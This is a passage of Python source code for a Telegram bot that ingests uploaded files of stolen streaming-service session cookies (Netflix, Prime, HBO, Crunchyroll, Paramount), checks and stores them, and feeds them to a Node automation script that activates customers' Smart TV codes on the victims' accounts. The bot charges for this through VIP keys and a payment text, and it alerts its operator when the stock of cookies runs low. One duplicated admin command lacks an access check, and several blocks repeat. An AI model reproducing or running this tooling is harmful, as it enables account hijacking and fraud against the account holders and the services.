            return await q.edit_message_text(texto_limite(), reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("👑 Adquirir VIP", callback_data="planes_vip")],[InlineKeyboardButton("🔑 Canjear Key", callback_data="canjear_key")],[InlineKeyboardButton("◀️ Menú", callback_data="menu")]]), parse_mode="HTML")
        if (data in ("checker_main","checker_verif","cofre_main") or data.startswith(("chkplat_","det_","varrer_"))) and not es_admin(u.id):
            return await q.answer("⛔ Solo administradores.", show_alert=True)
        if data == "smarttv_menu":
            await safe_answer()
            return await q.edit_message_text(text=texto_smarttv_menu(), reply_markup=kb_smarttv_menu(), parse_mode="HTML")

    if data in ["nf_modo_movil", "nf_modo_pc", "nf_modo_tv", "nf_modo_token", "gen_nftoken", "token_netflix", "movil_netflix", "pc_netflix", "accion_nftoken"]:
        return await gen_nftoken_callback(update, context)

    if (data in ("checker_main", "checker_verif", "cofre_main") or data.startswith(("chkplat_", "det_", "varrer_"))) and not es_admin(u.id):
        return await q.answer("⛔ Solo disponible para administradores.", show_alert=True)
    if data == "checker_main":
        esperando_checker.pop(u.id, None)
        await safe_answer()
        return await q.edit_message_text(f"🚀 TheKingMauChecker 🚀\n👋 ¡Hola, {nom}!\n\nEnvía un archivo <b>.txt</b>, <b>.cookie</b> o <b>.zip</b> para analizar y cargar.", reply_markup=kb_checker(), parse_mode="HTML")
    if data == "checker_verif":
        await safe_answer()
        return await q.edit_message_text("Selecciona la plataforma destino para leer tu archivo <b>.txt</b>:", reply_markup=kb_checker_plats(), parse_mode="HTML")
    if data.startswith("chkplat_"):
        plat_chk = data.split("_")[1]
        esperando_checker[u.id] = plat_chk
        await safe_answer()
        kb_c = InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Cancelar", callback_data="checker_main")]])
        return await q.edit_message_text(f"📥 Checker listo para <b>{plat_chk.upper()}</b>.\nEnvía ahora tu archivo <b>.txt</b> (o .cookie / .zip).", reply_markup=kb_c, parse_mode="HTML")
    if data == "cofre_main":
        await safe_answer()
        return await q.edit_message_text("╭ 🔓 ESTOQUE DO SEU COFRE\nPESSOAL", reply_markup=kb_cofre())
    if data.startswith("det_"):
        p_det = data.split("_")[1].lower()
        cant = len(obtener_fichas(p_det))
        await safe_answer()
        return await q.edit_message_text(f"⚡ THE KING MAU • COFRE : <b>{p_det.upper()}</b>\n\n📦 Activos en el cofre: <b>{cant}</b>\nPulsa <b>Varrer Agora</b> para depurar duplicados y basura.", reply_markup=kb_det(p_det), parse_mode="HTML")
    if data.startswith("varrer_"):
        p_var = data.split("_")[1].lower()
        antes, despues = varrer_cofre_plat(p_var)
        eliminados = max(0, antes - despues)
        imprimir_panel_termux()
        await q.answer(f"🧹 {p_var.upper()}: {antes} -> {despues} (-{eliminados})", show_alert=True)
        return await q.edit_message_text(f"🧹 <b>Varredura Concluída ({p_var.upper()})</b>\n\n• Antes: <b>{antes}</b>\n• Eliminados / Duplicados: <b>{eliminados}</b>\n• Activos ahora: <b>{despues}</b>", reply_markup=kb_det(p_var), parse_mode="HTML")

    if data.startswith("panel_"):
        p = data.replace("panel_", "").lower()
        if p in PLATS_SOLO_TV:
            return await iniciar_flujo_tv(update, p)
        if p == "netflix":
            if not bot_activo or len(obtener_fichas("netflix")) == 0:
                return await q.answer("⚠️ ¡STOCK AGOTADO!", show_alert=True)
            await safe_answer()
            return await q.edit_message_text(texto_netflix_central(), reply_markup=kb_netflix_central(), parse_mode="HTML")

    if data == "telemetria_netflix":
        fichas = obtener_fichas("netflix")
        if not fichas: return await q.answer("⚠️ ¡STOCK AGOTADO!", show_alert=True)
        await safe_answer()
        tel = extraer_telemetria(fichas[0])
        txt_tel = (
            "⚡ <b>THE KING MAU • NETFLIX CENTRAL</b> ⚡\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "ℹ️ <b>TELEMETRIA DA CONTA (COFRE)</b>\n"
            f"• Stock disponible: <b>{len(fichas)}</b>\n"
            f"• Plano: <b>{tel['plan']}</b>\n"
            f"• País / Região: <b>{tel['pais']}</b>\n"
            f"• Qualidade: <b>{tel['calidad']}</b>\n"
            f"• Telas / Perfis: <b>{tel['pantallas']}</b>\n"
            f"• Integridade: <b>{tel['integridad']}</b>"
        )
        tk_tel = InlineKeyboardMarkup([
            [InlineKeyboardButton("⬅️ Volver a Netflix Central", callback_data="panel_netflix")],
            [InlineKeyboardButton("⚡ Terminal Principal", callback_data="menu")]
        ])
        return await q.edit_message_text(txt_tel, reply_markup=tk_tel, parse_mode="HTML")

    if data.startswith("btn_"):
        plat_btn = data.replace("btn_", "").lower()
        return await iniciar_flujo_tv(update, plat_btn)

async def manejar_documento(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bot_activo or not update.message or not update.message.document: return
    u = update.effective_user
    if not u or not es_admin(u.id): return
    doc = update.message.document
    nombre_archivo = (doc.file_name or "").lower()
    plat = esperando_checker.get(u.id) or next((c for c in NOMBRES_DISPLAY if c in nombre_archivo), "netflix")

    if not (nombre_archivo.endswith(".txt") or nombre_archivo.endswith(".cookie") or nombre_archivo.endswith(".zip")):
        m_err = await update.message.reply_text("⚠️ Envía un archivo <b>.txt</b>, <b>.cookie</b> o <b>.zip</b>.", parse_mode="HTML")
        asyncio.create_task(_limpiar_chat(context, update.effective_chat.id, [m_err.message_id, update.message.message_id], 5))
        return

    msg_espera = await update.message.reply_text(f"🔍 Leyendo <code>{doc.file_name}</code> en Checker...", parse_mode="HTML")
    contenido_bytes = await (await doc.get_file()).download_as_bytearray()
    bloques = []
    if nombre_archivo.endswith(".zip"):
        try:
            with zipfile.ZipFile(io.BytesIO(contenido_bytes)) as zf:
                for info in zf.infolist():
                    if not info.is_dir() and (info.filename.lower().endswith(".txt") or info.filename.lower().endswith(".cookie")):
                        bloques.extend(parsear_bloques_txt(zf.read(info.filename).decode("utf-8", errors="ignore")))
        except Exception as e:
            await msg_espera.edit_text(f"❌ Error al leer ZIP: <code>{e}</code>", parse_mode="HTML")
            asyncio.create_task(_limpiar_chat(context, update.effective_chat.id, [msg_espera.message_id, update.message.message_id], 5))
            return
    else: bloques = parsear_bloques_txt(bytes(contenido_bytes).decode("utf-8", errors="ignore"))

    agregados = guardar_en_cofre(plat, bloques)
    esperando_checker.pop(u.id, None)
    imprimir_panel_termux()
    kb = InlineKeyboardMarkup([[InlineKeyboardButton("⚡ Terminal Principal", callback_data="menu")]])
    await msg_espera.edit_text(f"✅ <b>Checker Completado (TXT)</b>\n\n📄 Archivo: <code>{doc.file_name}</code>\n🎯 Plataforma: <b>{plat.upper()}</b>\n📦 Registros cargados: <b>{agregados}</b>", reply_markup=kb, parse_mode="HTML")
    asyncio.create_task(_limpiar_chat(context, update.effective_chat.id, [msg_espera.message_id, update.message.message_id], 5))

async def ejecutar_activacion(plat, cod, cookie):
    temp_file = f"temp_{os.getpid()}_{int(time.time()*1000)}_{random.randint(100,999)}.txt"
    try:
        with open(temp_file, "w", encoding="utf-8") as f: f.write(cookie)
        proc = await asyncio.create_subprocess_exec("node", "automotizador.js", str(plat), str(cod), str(temp_file), stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
        stdout, stderr = await proc.communicate()
        out = stdout.decode(errors="ignore").strip()
        err = stderr.decode(errors="ignore").strip()
        if out:
            print("[NODE OUT]:", out)
            registrar_log(f"[{plat.upper()}] OUT: {out}")
        if err:
            print("[NODE ERR]:", err)
            registrar_log(f"[{plat.upper()}] ERR: {err}")
        if "SUCCESS" in out: return "OK"
        if "ERROR_COOKIE_EXPIRADA" in out or "ERROR_FORMATO_COOKIE_NO_RECONOCIDO" in out: return "EXPIRADA"
        if "ERROR_SESION_O_SELECTOR" in out: return "SELECTOR"
        return "FAIL"
    except Exception as e:
        registrar_log(f"[{plat.upper()}] EXCEPCION: {e}")
        return "FAIL"
    finally:
        if os.path.exists(temp_file):
            try: os.remove(temp_file)
            except Exception: pass

async def cmd_backup(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u: return
    buf = io.BytesIO()
    archivos_incluidos = 0
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for plat, ruta in ARCHIVOS.items():
            if ruta and os.path.exists(ruta):
                zf.write(ruta, arcname=ruta)
                archivos_incluidos += 1
        if os.path.exists("bot.log"):
            zf.write("bot.log", arcname="bot.log")
    if archivos_incluidos == 0:
        return await update.message.reply_text("⚠️ No hay archivos de inventario para respaldar.")
    buf.seek(0)
    fecha_str = datetime.now().strftime("%Y%m%d_%H%M")
    await update.message.reply_document(
        document=buf,
        filename=f"backup_kingbot_{fecha_str}.zip",
        caption=f"📦 <b>Respaldo completo</b> ({archivos_incluidos} inventarios incluidos).",
        parse_mode="HTML"
    )

async def _limpiar_chat(context, chat_id, msg_ids, segs=15):
    await asyncio.sleep(segs)
    for mid in msg_ids:
        if not mid:
            continue
        try:
            await context.bot.delete_message(chat_id=chat_id, message_id=mid)
        except Exception:
            pass

CMD_A_PLAT = {"pv": "prime", "hb": "hbo", "cr": "crunchyroll", "pa": "paramount"}

async def cmd_plat_directo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u or not bot_activo: return
    if context.args:
        return await proc_cod(update, context)
    cmd = update.message.text.split()[0].lstrip("/").split("@")[0].lower()
    plat = CMD_A_PLAT.get(cmd)
    if not plat: return
    if len(obtener_fichas(plat)) == 0:
        return await update.message.reply_text("⚠️ <b>Stock agotado.</b>", parse_mode="HTML")
    esperando_codigo[u.id] = {"plataforma": plat, "tiempo": time.time()}
    await update.message.reply_text(texto_activacion_tv(plat), reply_markup=teclado_activacion_tv(plat), parse_mode="HTML")

async def proc_cod(update, context):
    u = update.effective_user
    if not u or not bot_activo: return
    txt_in = (update.message.text or "").strip().upper()
    if u.id in esperando_key or txt_in.startswith("KING-"):
        esperando_key.discard(u.id)
        if txt_in not in KEYS_VIP:
            return await update.message.reply_text("❌ <b>Clave inválida o usada.</b>", parse_mode="HTML")
        dias = int(KEYS_VIP.pop(txt_in)); _jsave("keys.json", KEYS_VIP)
        VIPS[str(u.id)] = int(time.time() + dias * 86400) if dias > 0 else 0; _jsave("vips.json", VIPS)
        return await update.message.reply_text(f"🎉 <b>¡VIP ACTIVADO!</b> ({dias} días)" if dias > 0 else "🎉 <b>¡VIP PERMANENTE ACTIVADO!</b>", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⚡ Menú", callback_data="menu")]]), parse_mode="HTML")
    if not puede_activar(u.id):
        esperando_codigo.pop(u.id, None)
        return await update.message.reply_text(texto_limite(), reply_markup=kb_planes(), parse_mode="HTML")
    t = update.message.text.strip()
    p = None
    for pref, plat_cmd in (("/tv ", "netflix"), ("/pv ", "prime"), ("/hb ", "hbo"), ("/cr ", "crunchyroll"), ("/pa ", "paramount")):
        if t.lower().startswith(pref):
            p = plat_cmd
            t = t[len(pref):].strip()
            break
    if not p:
        if u.id not in esperando_codigo: return
        p = esperando_codigo[u.id]["plataforma"]
    t = normalizar_codigo_tv(t)
    if es_codigo_falso(t, p):
        return await update.message.reply_text("❌ <b>Código inválido o incorrecto.</b>\nVerifique y envíe nuevamente.", parse_mode="HTML")
    global tv_en_cola
    tv_en_cola += 1
    turno = tv_en_cola
    msg_ini = f"⏳ <b>En cola (Turno #{turno})</b> para <b>{p.upper()} TV</b>...\n<i>Esperando que termine la activación anterior.</i>" if TV_LOCK.locked() else f"🔄 Conectando a <b>{p.upper()} TV</b>..."
    m_p = await update.message.reply_text(msg_ini, parse_mode="HTML")
    async with TV_LOCK:
        tv_en_cola = max(0, tv_en_cola - 1)
        try:
            await m_p.edit_text(f"🌐 <b>Abriendo portal {p.upper()} TV...</b>\n🔑 Código: <code>{t}</code>", parse_mode="HTML")
        except Exception:
            pass
        res_act, f_txt = "EXPIRADA", None
        for intento in range(15):
            if intento in (2, 5, 9):
                try: await m_p.edit_text(f"🍪 <b>Verificando cuenta activa ({intento+1}/15)...</b>\n📺 Plataforma: <b>{p.upper()}</b>", parse_mode="HTML")
                except Exception: pass
            f_txt = consumir_ficha(p)
            if not f_txt:
                res_act = "SIN_STOCK"
                break
            imprimir_panel_termux()
            res_act = await ejecutar_activacion(p, t, f_txt)
            if res_act != "EXPIRADA":
                break
            try:
                await m_p.edit_text(f"🔄 Cookie expirada descartada, probando siguiente ({intento + 2})...", parse_mode="HTML")
            except Exception:
                pass

        esperando_codigo.pop(u.id, None)
        imprimir_panel_termux()
        filas_tk = [[InlineKeyboardButton("🔄 Activar otra TV", callback_data=f"btn_{p}")]]
        if es_admin(u.id):
            filas_tk.append([InlineKeyboardButton("🍪 Mis Cookies", callback_data=f"det_{p}")])
        filas_tk.append([InlineKeyboardButton("🏠 Menú", callback_data="menu")])
        tk = InlineKeyboardMarkup(filas_tk)
        if res_act == "OK":
            activaciones_hoy[u.id] = activaciones_hoy.get(u.id, 0) + 1; registrar_uso_gratis(u.id)
            await m_p.edit_text(f"🎉 <b>¡{p.upper()} ACTIVADO CON ÉXITO!</b>\n━━━━━━━━━━━━━━━━━━\n📺 <b>Código:</b> <code>{t}</code>\n🔑 <b>Fuente:</b> cookies del cofre\n✅ <i>¡Tu Smart TV ya está lista para ver!</i>", reply_markup=tk, parse_mode="HTML")
            asyncio.create_task(_limpiar_chat(context, update.effective_chat.id, [update.message.message_id], 15))
        elif res_act == "SIN_STOCK":
            await m_p.edit_text(f"⚠️ <b>Stock agotado en {p.upper()}.</b> Todas las cookies probadas habían expirado.", reply_markup=tk, parse_mode="HTML")
        elif res_act == "EXPIRADA":
            await m_p.edit_text(f"⚠️ <b>Se descartaron 15 cookies expiradas en {p.upper()}.</b>\nEnvía un código nuevo para continuar con las restantes.", reply_markup=tk, parse_mode="HTML")
        elif res_act == "SELECTOR":
            if f_txt: devolver_ficha(p, f_txt)
            await m_p.edit_text(f"⚠️ <b>{p.upper()} TV bloqueó la carga o no mostró el formulario.</b> Revisa el dominio/región de la cookie en <code>bot.log</code>.", reply_markup=tk, parse_mode="HTML")
        else:
            if f_txt: devolver_ficha(p, f_txt)
            await m_p.edit_text(f"❌ <b>Falló la activación en {p.upper()} TV.</b> El código expiró o es inválido.", reply_markup=tk, parse_mode="HTML")
            asyncio.create_task(_limpiar_chat(context, update.effective_chat.id, [m_p.message_id, update.message.message_id], 10))
    registrar_stat_tv(p, res_act == "OK", res_act)
    await alertar_stock_bajo(context.bot, p)

async def cmd_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u: return
    esperando_checker.pop(u.id, None)
    total_stock = sum(len(obtener_fichas(k)) for k in NOMBRES_DISPLAY)
    estado = "🟢 ONLINE" if bot_activo else "🔴 PAUSADO"
    txt = (
        "🎛️ <b>PANEL DE ACCESO RÁPIDO</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"• Estado del motor: <b>{estado}</b>\n"
        f"• Stock total en cofre: <b>{total_stock}</b> fichas\n"
        f"• Activaciones hoy: <b>{activaciones_hoy.get(u.id, 0)}</b>\n\n"
        "<i>Elige un acceso directo:</i>"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("📺 Smart TV", callback_data="smarttv_menu"), InlineKeyboardButton("🔴 Netflix Central", callback_data="panel_netflix")],
        [InlineKeyboardButton("🔍 Subir / Checker", callback_data="checker_verif"), InlineKeyboardButton("🍪 Gestionar Cofre", callback_data="cofre_main")],
        [InlineKeyboardButton("🏠 Ir a Inicio (/start)", callback_data="start")]
    ])
    await update.message.reply_text(txt, reply_markup=kb, parse_mode="HTML")

async def cmd_stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u: return
    await update.message.reply_text(texto_disponibilidad(), reply_markup=kb_disponibilidad(), parse_mode="HTML")

async def cmd_ayuda(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u: return
    txt = (
        "ℹ️ <b>GUÍA DE COMANDOS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🏠 /start — Terminal principal\n"
        "🎛️ /menu — Panel de acceso rápido\n"
        "📺 /tv — Menú Smart TV o <code>/tv CÓDIGO</code>\n"
        "📱 /phone — Panel de sesión móvil\n"
        "💻 /pc — Panel de sesión PC\n"
        "📊 /stats — Ver stock disponible del cofre\n"
        "📦 /backup — Descargar respaldo en ZIP"
    )
    kb = InlineKeyboardMarkup([[InlineKeyboardButton("⚡ Terminal Principal", callback_data="menu")]])
    await update.message.reply_text(txt, reply_markup=kb, parse_mode="HTML")

async def cmd_tv_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u: return
    if context.args:
        return await proc_cod(update, context)
    await update.message.reply_text(texto_smarttv_menu(), reply_markup=kb_smarttv_menu(), parse_mode="HTML")

async def cmd_sesion_panel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u: return
    if len(obtener_fichas("netflix")) == 0:
        return await update.message.reply_text("⚠️ <b>Stock agotado en Netflix.</b>", parse_mode="HTML")
    await update.message.reply_text(texto_netflix_central(), reply_markup=kb_netflix_central(), parse_mode="HTML")

async def cmd_addadmin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u: return
    if not context.args or not context.args[0].isdigit():
        return await update.message.reply_text("⚠️ Uso: <code>/addadmin ID_TELEGRAM</code>", parse_mode="HTML")
    nuevo_id = int(context.args[0])
    if nuevo_id not in ADMINS:
        ADMINS.append(nuevo_id)
        guardar_admins()
    await update.message.reply_text(f"✅ Administrador agregado: <code>{nuevo_id}</code>", parse_mode="HTML")

async def cmd_deladmin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u: return
    if not context.args or not context.args[0].isdigit():
        return await update.message.reply_text("⚠️ Uso: <code>/deladmin ID_TELEGRAM</code>", parse_mode="HTML")
    borrar_id = int(context.args[0])
    if borrar_id in ADMINS_BASE:
        return await update.message.reply_text("⛔ No se puede eliminar al propietario principal.")
    if borrar_id in ADMINS:
        ADMINS.remove(borrar_id)
        guardar_admins()
    await update.message.reply_text(f"🗑️ Administrador eliminado: <code>{borrar_id}</code>", parse_mode="HTML")

async def cmd_setpago(u_obj, ctx):
    u = u_obj.effective_user
    if not u or not es_admin(u.id): return
    t = u_obj.message.text.partition(" ")[2].strip()
    if not t: return await u_obj.message.reply_text("Uso: <code>/setpago Nequi: 300... | 30 días: $15.000</code>", parse_mode="HTML")
    _jsave("pago.json", {"texto": t})
    await u_obj.message.reply_text("✅ <b>Datos de pago guardados.</b>", parse_mode="HTML")

async def cmd_genkey(u_obj, ctx):
    u = u_obj.effective_user
    if not u or not es_admin(u.id): return
    dias = int(ctx.args[0]) if ctx.args and ctx.args[0].isdigit() else 30
    alf = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
    k = f"KING-{''.join(random.choice(alf) for _ in range(4))}-{''.join(random.choice(alf) for _ in range(4))}"
    KEYS_VIP[k] = dias; _jsave("keys.json", KEYS_VIP)
    await u_obj.message.reply_text(f"🔑 <b>Key:</b> <code>{k}</code> ({dias if dias>0 else 'Permanente'} días)", parse_mode="HTML")

async def cmd_addvip(u_obj, ctx):
    u = u_obj.effective_user
    if not u or not es_admin(u.id) or not ctx.args or not ctx.args[0].isdigit(): return
    dias = int(ctx.args[1]) if len(ctx.args) > 1 and ctx.args[1].isdigit() else 0
    VIPS[ctx.args[0]] = int(time.time() + dias * 86400) if dias > 0 else 0; _jsave("vips.json", VIPS)
    await u_obj.message.reply_text(f"⭐ VIP activado para <code>{ctx.args[0]}</code>", parse_mode="HTML")

async def cmd_addadmin(u_obj, ctx):
    u = u_obj.effective_user
    if not u or not es_admin(u.id) or not ctx.args or not ctx.args[0].isdigit(): return
    nid = int(ctx.args[0])
    if nid not in ADMINS: ADMINS.append(nid); _jsave("admins.json", ADMINS)
    await u_obj.message.reply_text(f"✅ Admin agregado: <code>{nid}</code>", parse_mode="HTML")

TV_LOCK = asyncio.Lock()
tv_en_cola = 0
alerta_stock_ts = {}

def normalizar_codigo_tv(txt):
    return re.sub(r"[^A-Z0-9]", "", (txt or "").upper())

def registrar_stat_tv(plat, ok, detalle=""):
    hoy = datetime.now().strftime("%Y-%m-%d")
    d = _jload("tv_stats.json", {})
    if hoy not in d:
        d = {hoy: {}}
    p = str(plat).lower()
    st = d[hoy].setdefault(p, {"ok": 0, "fail": 0, "last_err": ""})
    if ok:
        st["ok"] += 1
    else:
        st["fail"] += 1
        if detalle:
            st["last_err"] = str(detalle)[:80]
    _jsave("tv_stats.json", d)

def contar_stock_plat(plat):
    p = str(plat).lower()
    for ruta in (f"cookies/{p}", p, f"cofre/{p}"):
        if os.path.isdir(ruta):
            return len([x for x in os.listdir(ruta) if x.endswith(".txt")])
    for arch in (f"{p}.txt", f"cookies_{p}.txt"):
        if os.path.isfile(arch):
            with open(arch, "r", encoding="utf-8", errors="ignore") as cf:
                c = cf.read()
            return max(c.count("NETSCAPE"), len([b for b in c.split("\n\n") if b.strip()]))
    return -1

async def alertar_stock_bajo(bot, plat):
    stock = contar_stock_plat(plat)
    if 0 <= stock < 3:
        ahora = time.time()
        if ahora - alerta_stock_ts.get(plat, 0) > 1800:
            alerta_stock_ts[plat] = ahora
            try:
                await bot.send_message(
                    7540536474,
                    f"⚠️ <b>ALERTA DE STOCK CRÍTICO</b>\n• Plataforma: <b>{plat.upper()}</b>\n• Cookies restantes: <b>{stock}</b>\n<i>Sube nuevas cookies pronto para evitar fallos.</i>",
                    parse_mode="HTML"
                )
            except Exception:
                pass

async def cmd_tvstats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u or not es_admin(u.id): return
    hoy = datetime.now().strftime("%Y-%m-%d")
    st = _jload("tv_stats.json", {}).get(hoy, {})
    plats = ["netflix", "prime", "hbo", "crunchyroll", "paramount"]
    lineas = [f"📊 <b>ESTADÍSTICAS TV ({hoy})</b>\n━━━━━━━━━━━━━━━━━━━━"]
    for p in plats:
        info = st.get(p, {"ok": 0, "fail": 0, "last_err": ""})
        stk = contar_stock_plat(p)
        stk_txt = f"{stk} cookies" if stk >= 0 else "N/A"
        lineas.append(f"• <b>{p.upper()}:</b> ✅ {info['ok']} | ❌ {info['fail']} | 🍪 {stk_txt}")
    await update.message.reply_text("\n".join(lineas), parse_mode="HTML")

TV_LOCK = asyncio.Lock()
tv_en_cola = 0
alerta_stock_ts = {}

def normalizar_codigo_tv(txt):
    return re.sub(r"[^A-Z0-9]", "", (txt or "").upper())

def registrar_stat_tv(plat, ok, detalle=""):
    hoy = datetime.now().strftime("%Y-%m-%d")
    d = _jload("tv_stats.json", {})
    if hoy not in d:
        d = {hoy: {}}
    p = str(plat).lower()
    st = d[hoy].setdefault(p, {"ok": 0, "fail": 0, "last_err": ""})
    if ok:
        st["ok"] += 1
    else:
        st["fail"] += 1
        if detalle:
            st["last_err"] = str(detalle)[:80]
    _jsave("tv_stats.json", d)

def contar_stock_plat(plat):
    p = str(plat).lower()
    for ruta in (f"cookies/{p}", p, f"cofre/{p}"):
        if os.path.isdir(ruta):
            return len([x for x in os.listdir(ruta) if x.endswith(".txt")])
    for arch in (f"{p}.txt", f"cookies_{p}.txt"):
        if os.path.isfile(arch):
            with open(arch, "r", encoding="utf-8", errors="ignore") as cf:
                c = cf.read()
            return max(c.count("NETSCAPE"), len([b for b in c.split("\n\n") if b.strip()]))
    return -1

async def alertar_stock_bajo(bot, plat):
    stock = contar_stock_plat(plat)
    if 0 <= stock < 3:
        ahora = time.time()
        if ahora - alerta_stock_ts.get(plat, 0) > 1800:
            alerta_stock_ts[plat] = ahora
            try:
                await bot.send_message(
                    7540536474,
                    f"⚠️ <b>ALERTA DE STOCK CRÍTICO</b>\n• Plataforma: <b>{plat.upper()}</b>\n• Cookies restantes: <b>{stock}</b>\n<i>Sube nuevas cookies pronto para evitar fallos.</i>",
                    parse_mode="HTML"
                )
            except Exception:
                pass

async def cmd_tvstats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if not u or not es_admin(u.id): return
    hoy = datetime.now().strftime("%Y-%m-%d")
    st = _jload("tv_stats.json", {}).get(hoy, {})
    plats = ["netflix", "prime", "hbo", "crunchyroll", "paramount"]
    lineas = [f"📊 <b>ESTADÍSTICAS TV ({hoy})</b>\n━━━━━━━━━━━━━━━━━━━━"]
    for p in plats:
        info = st.get(p, {"ok": 0, "fail": 0, "last_err": ""})
        stk = contar_stock_plat(p)
        stk_txt = f"{stk} cookies" if stk >= 0 else "N/A"
        lineas.append(f"• <b>{p.upper()}:</b> ✅ {info['ok']} | ❌ {info['fail']} | 🍪 {stk_txt}")
    await update.message.reply_text("\n".join(lineas), parse_mode="HTML")

def main():
    req = HTTPXRequest(connection_pool_size=8, connect_timeout=30.0, read_timeout=30.0)
    app = ApplicationBuilder().token(TOKEN).request(req).post_init(post_init).post_shutdown(post_shutdown).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("menu", cmd_menu))
    app.add_handler(CommandHandler("stats", cmd_stats))
    app.add_handler(CommandHandler("ayuda", cmd_ayuda))
    app.add_handler(CommandHandler(["phone", "pc"], cmd_sesion_panel))
    app.add_handler(CommandHandler("backup", cmd_backup)); app.add_handler(CommandHandler("setpago", cmd_setpago)); app.add_handler(CommandHandler("tvstats", cmd_tvstats)); app.add_handler(CommandHandler("tvstats", cmd_tvstats)); app.add_handler(CommandHandler("genkey", cmd_genkey)); app.add_handler(CommandHandler("addvip", cmd_addvip)); app.add_handler(CommandHandler("addadmin", cmd_addadmin))
    app.add_handler(CommandHandler("addadmin", cmd_addadmin))
    app.add_handler(CommandHandler("deladmin", cmd_deladmin))
    app.add_handler(CallbackQueryHandler(manejar_botones))
    registrar_modulo_paramount(app)
    app.add_handler(CommandHandler("tv", cmd_tv_menu))
    for cmd in ("pv", "hb", "cr", "pa"):
        app.add_handler(CommandHandler(cmd, cmd_plat_directo))
    app.add_handler(MessageHandler(filters.Document.ALL, manejar_documento))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, proc_cod))
    async def _ignorar_red(update, context):
        from telegram.error import NetworkError, TimedOut
        if isinstance(context.error, (NetworkError, TimedOut)):
            return
        print(f"[!] Error: {context.error}")

    app.add_error_handler(_ignorar_red)
    import os, threading
    from http.server import HTTPServer, BaseHTTPRequestHandler
    def _render_web():
        port = int(os.environ.get("PORT", 10000))
        class H(BaseHTTPRequestHandler):
            def do_GET(self):
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"KingBot Activo")
            def log_message(self, *a): pass
        HTTPServer(("0.0.0.0", port), H).serve_forever()
    if os.environ.get("PORT"):
        threading.Thread(target=_render_web, daemon=True).start()

    app.run_polling(bootstrap_retries=-1, drop_pending_updates=True)

if __name__ == "__main__": main()
